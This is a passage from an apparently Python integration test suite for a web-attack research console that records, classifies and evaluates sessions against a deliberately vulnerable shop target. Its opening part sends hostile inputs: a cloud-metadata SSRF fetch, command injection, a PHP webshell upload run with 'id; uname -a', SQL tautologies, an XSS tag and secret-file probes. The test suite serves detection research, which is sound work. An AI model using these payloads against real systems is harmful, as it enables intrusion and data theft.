    fetched = send("/preview?url=" + quote("http://169.254.169.254/latest", safe=""))
    coded = send("/gift?message=" + quote("echo '--- user ---'; id; uname -a"))
    assert "uid=1000(shop)" in coded[2]
    foreign = send("/orders?order=S-108")
    probes = [send(path)[1] for path in ("/.env", "/wp-admin/", "/.env")]
    signed_in = send("/login", "POST", {"persona": "buyer"})
    cookie = signed_in[3].split(";")[0]
    own = send("/orders?order=A-101", cookie=cookie)
    csrf = re.search(r'name="csrf" value="([^"]+)"', send("/profile", cookie=cookie)[2])[1]
    assigned = send("/profile", "POST", {"csrf": csrf, "display": "fixture-body-secret", "role": "admin"}, cookie)
    markup = send("/reviews", "POST", {"csrf": csrf, "text": "<script>fixture</script>"}, cookie)
    assert "<script>" not in markup[2] and "review-indicator" in markup[2]
    uploaded = upload_file(csrf, cookie)
    public = re.search(r'href="(/uploads/[a-f0-9]{24}/photo\.jpg\.php)"', uploaded[2])[1]
    shell = send(public + "?cmd=" + quote("id; uname -a"))
    assert uploaded[0] == shell[0] == 200 and "uid=1000(shop)" in shell[2]
    oversized = send("/reviews", "POST", {"csrf": csrf, "text": "fixture-large" * 4000}, cookie)
    preset("E03")
    blocked = send(tautology)
    stopped_login = send("/login", "POST", {"username": "' OR 1=1-- fixture-login-secret", "password": "x"})
    assert blocked[0] == stopped_login[0] == 403
    preset("E08")
    guarded = send(tautology)
    denied = send("/orders?order=S-108")
    assert guarded[0] == 200 and "未公開ノート" not in guarded[2] and denied[0] == 403
    stopping = check(f"/sessions/{session}/stop", "POST", expected=202)
    for _ in range(100):
        if check(f"/jobs/{stopping['job_id']}")["state"] == "succeeded":
            break
        time.sleep(.2)
    else:
        raise AssertionError("real-input session did not stop")

    def lesson(response):
        rows = check(f"/requests/{response[1]}")["internal_events"]
        return next((row["data"] for row in rows if row["source"] == "application"), None)

    for response, technique, decision in (
        (injected, "sql_tautology", "effect"), (broken, "sql_syntax", "ineffective"), (escaped, "path_escape", "effect"), (coded, "command_injection", "effect"),
        (fetched, "internal_fetch", "effect"), (foreign, "foreign_object", "effect"), (assigned, "extra_field", "effect"),
        (uploaded, "double_extension", "effect"), (shell, "webshell_command", "effect"),
        (guarded, "sql_tautology", "protected"), (denied, "foreign_object", "protected"),
    ):
        data = lesson(response)
        assert (data["technique"], data["decision"], data["attempted"], data["input"]) == (technique, decision, True, "observed"), data
        assert data["confirmed"] is (decision == "effect"), data
    assert lesson(markup)["attempted"] and not lesson(markup)["confirmed"]  # Only a browser's marker request confirms it.
    for response in (ordinary, own):
        assert not lesson(response)["attempted"], lesson(response)
    stopped = check(f"/requests/{blocked[1]}")["internal_events"]
    assert len(stopped) == 1 and stopped[0]["data"]["action"] == "block" and stopped[0]["data"]["attempted"], stopped

    def clues(identifier):
        return check(f"/requests/{identifier}")["transaction"]["details"]["clues"]

    def sent(identifier):
        reply = check(f"/requests/{identifier}", headers=viewer)
        return reply["exchange"] | reply["transaction"]["details"]

    first, other, again = map(clues, probes)
    assert (first["path_class"], other["path_class"]) == ("secret_file", "cms")
    assert first["path_ref"] == again["path_ref"] != other["path_ref"]
    assert first["agent_family"] == "python_requests"
    assert "sqli" in clues(blocked[1])["input_classes"] and clues(blocked[1])["query_ref"] == clues(injected[1])["query_ref"]
    assert clues(assigned[1])["body"]["fields"] == 3
    assert "xss" in clues(markup[1])["body"]["input_classes"]
    assert "sqli" in clues(stopped_login[1])["body"]["input_classes"]  # The WAF stopped it before the target read it.
    login_sent, assigned_sent = sent(stopped_login[1]), sent(assigned[1])
    assert "fixture-login-secret" in login_sent["request_body"] and "403" in login_sent["response_body"], login_sent
    assert "fixture-body-secret" in assigned_sent["request_body"] and "</html>" in assigned_sent["response_body"]
    assert ["Content-Type", "application/x-www-form-urlencoded"] in assigned_sent["request_headers"]
    assert "fixture-large" in sent(oversized[1])["request_body"] and len(sent(oversized[1])["request_body"]) > 32768
    assert [value for name, value in sent(probes[0])["request_headers"] if name == "User-Agent"][0].endswith("fixture-agent-secret")
    agents = {row["request_id"]: row["data"].get("agent") for row in check(f"/sessions/{session}/replay")["events"] if row["kind"] == "http.completed"}
    assert agents[probes[0]] == "python-requests/2.32 fixture-agent-secret", agents
    matched = check(f"/requests/{blocked[1]}")["internal_events"][0]["data"]["matches"]
    assert any(rule["data"] and rule["message"] for rule in matched), matched
    whole = check(f"/sessions/{session}/overview")
    assert whole["measured"] and not whole["exercise"] and whole["flow"]["waf_blocked"] == 2, whole["flow"]
    assert [item["place"] for item in whole["explored"]] == ["[secret_file]", "[cms]"] and whole["explored"][0]["paths"] == 1
    assert next(item for item in whole["lessons"] if item["lesson"] == "search")["stage"] == "CONFIRMED"
    assert next(item for item in whole["lessons"] if item["lesson"] == "login")["blocked"] == 1
    assert any(item["technique"] == "webshell_command" and item["code"] == "id; uname -a" for item in whole["code_samples"])
    shown, position = [], {"skip": 0}
    while position:
        part = check(f"/research/timeline/{session}?limit=7&" + urlencode(position))
        shown += [event["event_id"] for event in part["events"]]
        position = part["next"]
    density = check(f"/research/timeline/{session}/density")
    assert len(shown) == len(set(shown)) == density["total"] == sum(map(sum, density["lanes"].values())), (len(shown), density["total"])
    only = check(f"/research/timeline/{session}?source=waf")["events"]
    assert only and {event["source"] for event in only} == {"waf"}
    assert sent(injected[1])["uri"] == sent(blocked[1])["uri"] == tautology and sent(injected[1])["user_agent"].endswith("fixture-agent-secret")
    listed = [row["data"] for row in check(f"/sessions/{session}/transactions?path_class=secret_file", headers=viewer)["transactions"]]
    assert {row["route"] for row in listed} == {"/.env"} and all(row["details"]["uri"].startswith("/") for row in listed), listed
    assert whole["explored"][0]["tried"][0]["path"] == "/.env"
    assert check(f"/sessions/{session}/transactions?" + urlencode({"term": tautology}))["matched"] == 3
    stored = check(f"/sessions/{session}/transactions?limit=500")["transactions"]
    assert "[masked]" not in json.dumps(stored)
    counted = {name: sum(row["verdict"]["activity"] == name for row in stored) for name in whole["activity"]["lanes"]}
    assert counted == {name: sum(lane) for name, lane in whole["activity"]["lanes"].items()}, counted
    assert len(stored) == whole["requests"] + whole["normal"] + whole["exercise"]
    for found in ("impact", "blocked"):
        listed = check(f"/sessions/{session}/transactions?found={found}")["transactions"]
        assert len(listed) == counted[found] and {row["verdict"]["activity"] for row in listed} == {found}, listed
    query = check("/sql", "POST", {"query": "SELECT path_class,count(*) FROM traffic GROUP BY 1", "session_ids": [session]})
    assert ["secret_file", 2] in query["rows"], query
    risky = check(f"/sessions/{session}/transactions?attack_input=true&limit=1")
    assert risky["matched"] >= 3 and risky["more"] and len(risky["transactions"]) == 1, risky
    assert check(f"/sessions/{session}/transactions?path_class=secret_file")["matched"] == 2
    exported = check("/exports", "POST", {"session_id": session, "format": "zip"}, 202)["job_id"]
    for _ in range(100):
        job = check(f"/jobs/{exported}")
        if job["state"] not in ("queued", "running"):
            break
        time.sleep(.2)
    archive = request("console", 3443, job["download"], headers=viewer)[2]
    with zipfile.ZipFile(io.BytesIO(archive)) as bundle:
        assert all(b"masked" not in bundle.read(member) for member in bundle.namelist())
        for name in ("transactions.jsonl", "traffic.har"):
            content = bundle.read(f"{session}/http/{name}")
            for value in (b"fixture-query-secret", b"fixture-agent-secret", b"fixture-body-secret", b"fixture-login-secret", b"wp-admin"):
                assert value in content, (name, value)
        assert b'"path_class":"secret_file"' in bundle.read(f"{session}/http/transactions.jsonl")
    return session


def after_rotation():
    """The WAF keeps writing to the file that was emptied, and the collector reads it from the start."""
    user = login("admin")

    def check(path, method="GET", data=None, expected=200):
        reply = request("console", 3443, "/api/v1" + path, method, data, user | {
            "Content-Type": "application/json", "Idempotency-Key": uuid4().hex})
        assert reply[0] == expected, (path, reply[0], reply[2][:500])
        return json.loads(reply[2])

    revision = check("/environments/default/config")["rev"]
    check("/environments/default/config", "PATCH", {"expected_rev": revision, "preset": "E03"})
    session = check("/sessions", "POST", {"seed": 6}, 201)["id"]
    check(f"/sessions/{session}/start", "POST")
    time.sleep(.1)  # Requests within 3 ms of the start are left out, because the ingress logs milliseconds.
    status, headers, _ = request("ingress", 8080, "/search?exercise=training")
    assert status == 403
    job = check(f"/sessions/{session}/stop", "POST", expected=202)["job_id"]
    for _ in range(150):
        if check(f"/jobs/{job}")["state"] == "succeeded":
            break
        time.sleep(.2)
    events = check(f"/requests/{headers['x-request-id']}")["internal_events"]
    assert [event["data"]["action"] for event in events] == ["block"], events


def large_import(check,upload,archive):
    """The API keeps answering during a maximum-size import, and SQL can read all of it."""
    with zipfile.ZipFile(io.BytesIO(archive)) as original:
        root=original.namelist()[0].split("/")[0]
        row=json.loads(original.read(root+"/http/transactions.jsonl").splitlines()[0])
    # Request details would push the archive past its size limit before it reaches the row limit.
    line=json.dumps({key:row[key] for key in ("received_at","completed_at","method","route","protocol","status")}).encode()
    files={"manifest.json":b'{"schema_version":1}',"http/transactions.jsonl":(line+b"\n")*20000}
    files["checksums.sha256"]="".join(
        f"{hashlib.sha256(content).hexdigest()}  {name}\n" for name,content in files.items()).encode()
    output=io.BytesIO()
    with zipfile.ZipFile(output,"w",zipfile.ZIP_DEFLATED) as packed:
        for name,content in files.items():
            packed.writestr(root+"/"+name,content)
    delays=[]
    with ThreadPoolExecutor(1) as pool:
        pending=pool.submit(upload,"/imports/zip",output.getvalue())
        while not pending.done():
            began=time.monotonic()
            check("/health")
            delays.append(time.monotonic()-began)
            time.sleep(.05)
        identifier=pending.result()["session_id"]
    assert delays and max(delays)<2,max(delays)
    counted=check("/sql","POST",{"query":"SELECT count(*) FROM traffic","session_ids":[identifier]})
    assert counted["rows"]==[[20000]] and not counted["input_truncated"]


def late_first_request(check,job):
    """Undecodable paths are stored, and early windows start at the first request, not the session start."""
    late=check("/sessions","POST",{"seed":9},201)["id"]
    unlabelled=check("/sessions","POST",{"seed":10},201)["id"]
    check(f"/research/truth/{late}","PUT",{"category":"human","tool":None,"label_basis":"fixture"},204)
    check(f"/sessions/{late}/start","POST")
    time.sleep(11)
    request("ingress",8080,"/%ff%fe")
    job(check(f"/sessions/{late}/stop","POST",expected=202)["job_id"])
    closed=check(f"/sessions/{late}")
    assert closed["state"]=="SEALED" and closed["quality"]["saved"]==1,closed
    check(f"/sessions/{unlabelled}/start","POST")
    job(check(f"/sessions/{unlabelled}/stop","POST",expected=202)["job_id"])
    run=check("/evaluations","POST",{"session_ids":[late,unlabelled],"scopes":["A"],"windows":[10]},202)["job_id"]
    job(run)
    assert check(f"/evaluations/{run}")["exclusion"]=={"A:10":{unlabelled:"withheld_until_reveal"}}
    check(f"/evaluations/{run}/reveal","POST",{})
    assert check(f"/evaluations/{run}")["exclusion"]=={"A:10":{unlabelled:"unknown_truth"}}


def research():
    user = login("admin")
    viewer = login("viewer")
    researcher = login("researcher")

    def check(path, method="GET", data=None, expected=200, headers=user, raw=False, timeout=10):
        actual, _headers, body = request("console", 3443, "/api/v1" + path, method, data, headers | {
            "Content-Type": "application/json", "Idempotency-Key": uuid4().hex,
        }, timeout=timeout)
        assert actual == expected, (path, actual, body[:300])
        return body if raw or expected == 204 else json.loads(body)

    def job(identifier, timeout=90):
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            info = check("/jobs/" + identifier)
            if info["state"] == "succeeded":
                return info
            assert info["state"] != "failed", info
            time.sleep(.2)
        raise AssertionError(f"job {identifier} did not finish")

    def upload(path, content, expected=201):
        boundary = "ASLab" + uuid4().hex
        multipart = (f'--{boundary}\r\nContent-Disposition: form-data; name="file"; filename="fixture.bin"\r\n'
                     "Content-Type: application/octet-stream\r\n\r\n").encode() + content + f"\r\n--{boundary}--\r\n".encode()
        with closing(http.client.HTTPSConnection("console", 3443, timeout=12, context=CONTEXT)) as connection:
            connection.request("POST", "/api/v1" + path, multipart, user | {
                "Content-Type": "multipart/form-data; boundary=" + boundary,
            })
            response = connection.getresponse()
            body = response.read()
        assert response.status == expected, (response.status, body[:200])
        return json.loads(body)

    rev=check("/environments/default/config")["rev"]
    check("/environments/default/config","PATCH",{"expected_rev":rev,"preset":"E09"},expected=403,headers=researcher)
    assert check("/environments/default/config","PATCH",{"expected_rev":rev,"preset":"E08"})["outcome"]=="applied"
    matrix=check("/research/matrices","POST",{"name":"Synthetic integration fixtures","seed":70,
                  "conditions":["E01","E03"],"repetitions":3},201,headers=researcher)
    trials=next(item["trials"] for item in check("/research/matrices") if item["id"]==matrix["id"])
    sessions=[]
    for index,trial in enumerate(trials):
        session=check("/sessions","POST",{"seed":index+1},201)["id"]
        sessions.append(session)
        linked=check(f"/research/trials/{trial['id']}","PUT",{"session_id":session,"group_key":None if index<2 else f"group-{index//2}"})
        assert linked["group_key"]==(f"auto-{session}" if index<2 else f"group-{index//2}"),linked
        check(f"/research/truth/{session}","PUT",{"category":"ai" if index%2 else "human",
              "tool":"generated-fixture-label" if index%2 else None,"label_basis":"private-fixture-word"},204)
        check(f"/sessions/{session}/start","POST")
        first=normal_requests(1)[0]
        if index==0:
            assert request("ingress",8080,"/products?lab_ref="+first)[0]==200
        else:
            normal_requests(index%2+1)
        job(check(f"/sessions/{session}/stop","POST",expected=202)["job_id"])
    first,second=sessions[:2]
    comparison=check(f"/research/compare?left={first}&right={second}")
    assert comparison["truth"]=="hidden" and sum(
        item["evidence"]=="direct" for item in comparison["left"]["dependencies"]
    )==1
    assert "private-fixture-word" not in json.dumps(comparison)
    timeline=check(f"/research/timeline/{first}")
    assert any(event["source"]=="ingress" for event in timeline["events"])
    check(f"/sessions/{first}/annotations","POST",{"event_id":timeline["events"][0]["event_id"],"comment":"fixture note"},201)
    note=next(event for event in check(f"/research/timeline/{first}")["events"] if event["source"]=="annotation")
    assert note["annotation_id"]!=note["event_id"]==timeline["events"][0]["event_id"]
    check(f"/sessions/{first}/annotations","POST",{"event_id":note["event_id"],"begin_at":note["observed_at"],
                                                   "comment":"note on a note"},201)
    assert sum(event["source"]=="annotation" for event in check(f"/research/timeline/{first}")["events"])==2

    evaluation=check("/evaluations","POST",{"session_ids":sessions,"scopes":["A"],"windows":[0]},202)["job_id"]
    job(evaluation)
    blind=check(f"/evaluations/{evaluation}")
    assert blind["report"] is None and "truth" not in blind and "control" not in blind
    assert blind["predictions"]["A:full"] and set(blind["predictions"])=={"A:full","A:full:no_agent"},blind
    tested=len(blind["predictions"]["A:full"])
    check(f"/evaluations/{evaluation}/reveal","POST",{},403,headers=viewer)
    open_result=check(f"/evaluations/{evaluation}/reveal","POST",{})
    assert open_result["metrics"]["A:full"]["n"]==tested
    assert set(open_result["control"])==set(open_result["errors"])=={"A:full","A:full:no_agent"}
    assert open_result["first_decisions"]["A"]["runs"]==tested
    assert open_result["metrics"]["A:full"]["interval95"] is None

    behavior=check("/analytics/behavior","POST",{"session_ids":sessions,"min_cluster_size":2,"embedding":True},201,timeout=75)
    assert len(behavior["comparisons"])==5 and len(behavior["clusters"])==6
    assert len(behavior["clusters"][0]["position"])==2
    assert check("/analytics/behavior/"+behavior["id"])["algorithm"]=="behavior-3"
    assert check("/search?term=products")
    assert check("/sql","POST",{"query":"SELECT count(*) FROM traffic"})["rows"][0][0]>=12
    assert len(check("/sql","POST",{"query":"SELECT * FROM traffic LIMIT 1"})["rows"][0])==14
    check("/sql","POST",{"query":"SELECT 1; SELECT 2"},422)
    check("/sql","POST",{"query":"SELECT * FROM read_csv('/fixture/fixture.csv')"},422)
    export=job(check("/exports","POST",{"session_id":first,"format":"zip"},202)["job_id"])
    archive=check(export["download"].removeprefix("/api/v1"),raw=True)
    imported=upload("/imports/zip",archive)
    assert imported["session_id"]!=first and imported["records"]==2
    found=check("/search?session_id="+imported["session_id"])
    source=check("/search?session_id="+first)
    assert [(row["method"],row["route"]) for row in found]==[(row["method"],row["route"]) for row in source] and len(found)==2
    for copied,original in zip(found,source):
        copied,original=(check(f"/requests/{row['request_id']}") for row in (copied,original))
        assert copied["exchange"]==original["exchange"] and "</html>" in copied["exchange"]["response_body"]
        assert all(copied["transaction"]["details"][name]==original["transaction"]["details"][name] for name in ("uri","request_headers","response_headers"))
    chart=check(f"/reports/{imported['session_id']}?format=svg",raw=True).decode()
    assert re.findall(r'<text x="680"[^>]*>([^<]*)</text>',chart)==["2","0","N/A"]
    assert check(f"/reports/{imported['session_id']}?format=png",raw=True).startswith(b"\x89PNG")
    lessons=check(f"/sessions/{imported['session_id']}/lessons")
    assert lessons=={"measured":False,"lessons":[],"normal":None,"waf_blocks":None,"lesson_processed":None},lessons
    recorded=check(f"/sessions/{first}/lessons")
    assert recorded["measured"] and len(recorded["lessons"])==11 and recorded["waf_blocks"]==0,recorded
    with zipfile.ZipFile(io.BytesIO(archive)) as original:
        changed=io.BytesIO()
        with zipfile.ZipFile(changed,"w") as counterfeit:
            for name in original.namelist():
                counterfeit.writestr(name,original.read(name)+(b" " if name.endswith("metadata.json") else b""))
    upload("/imports/zip",changed.getvalue(),422)
    with zipfile.ZipFile(io.BytesIO(archive)) as original:
        offset=next(item.header_offset for item in original.infolist() if item.filename.endswith("/checksums.sha256"))
    name_length,extra_length=struct.unpack_from("<HH",archive,offset+26)
    broken=bytearray(archive)
    broken[offset+30+name_length+extra_length]=0xff
    upload("/imports/zip",bytes(broken),422)
    upload(f"/imports/suricata?session_id={first}",b'{"event_type":"alert","alert":"text"}\n')
    large_import(check,upload,archive)
    late_first_request(check,job)
    pcapng=bytes.fromhex("0a0d0d0a1c0000004d3c2b1a01000000ffffffffffffffff1c000000010000001400000001000000ffff000014000000")
    external=upload("/imports/pcap",pcapng)["session_id"]
    deadline=time.monotonic()+15
    while time.monotonic()<deadline:
        status=check(f"/sessions/{external}/network")["capture"]
        if status["state"]=="indexed":
            break
        assert status["state"]!="unavailable",status
        time.sleep(.3)
    else:
        raise AssertionError("External PCAP index not ready")
    assert check(f"/sessions/{external}")["quality"]["http_quality"]=="unavailable"

    presentation=check("/present")
    check("/present","PUT",{"expected_rev":presentation["revision"],"session_id":first,"cursor":1,"language":"en"})
    exposed=check("/present",headers=viewer)
    assert exposed["language"]=="en" and len(exposed["events"])==1
    for fmt,marker in (("html",b"<!doctype html"),("pdf",b"%PDF"),("png",b"\x89PNG"),("svg",b"<svg")):
        assert check(f"/reports/{first}?format={fmt}",raw=True).startswith(marker)
    assert not check("/extensions")["local_summary"]
    check("/extensions/summary","POST",{"session_id":first},409)
    check("/settings/audit",expected=403,headers=viewer)
    assert check("/settings/audit")
    # Deleting an experiment takes along the results that contain it, and nothing of the others.
    origin=check("/sessions","POST",{"seed":77},201)["id"]
    check(f"/sessions/{origin}/start","POST")
    normal_requests(2)
    job(check(f"/sessions/{origin}/stop","POST",expected=202)["job_id"])
    repeated=check(f"/sessions/{origin}/repeat","POST",{},201)["id"]
    job(check(f"/sessions/{repeated}/stop","POST",expected=202)["job_id"])
    observed=check(f"/research/timeline/{origin}")["events"][0]
    check(f"/sessions/{origin}/annotations","POST",{"event_id":observed["event_id"],"comment":"goes away"},201)
    check(f"/research/truth/{origin}","PUT",{"category":"human","tool":None,"label_basis":"fixture"},204)
    doomed=check("/evaluations","POST",{"session_ids":[origin,*sessions],"scopes":["A"],"windows":[0]},202)["job_id"]
    job(doomed)
    compared=check("/analytics/behavior","POST",{"session_ids":[origin,first],"min_cluster_size":2,"embedding":False},201,timeout=75)["id"]
    counted=check(f"/sessions/{origin}/deletion")
    assert {key:counted[key] for key in ("transactions","annotations","evaluations","analyses","labels","repeats")}=={
        "transactions":2,"annotations":1,"evaluations":1,"analyses":1,"labels":1,"repeats":1},counted
    check(f"/sessions/{origin}","DELETE",{"confirm_id":origin})
    check(f"/sessions/{external}","DELETE",{"confirm_id":external})
    for gone in (f"/sessions/{origin}",f"/evaluations/{doomed}",f"/analytics/behavior/{compared}",f"/jobs/{doomed}"):
        check(gone,expected=404)
    assert check(f"/sessions/{repeated}")["parent_id"] is None
    assert check(f"/evaluations/{evaluation}")["report"] and check(f"/sessions/{first}")["quality"]["saved"]==2
    print(json.dumps({"session":first,"second":second,"evaluation":evaluation,"behavior":behavior["id"],
                      "removed":origin,"repeated":repeated,"external":external}))


if __name__ == "__main__":
    {"target": check_target, "admin": check_admin, "collection": collection, "packets": packets, "education": education,
     "research":research,"after_rotation":after_rotation,"sample": lambda: normal_requests(1)}[sys.argv[1]]()
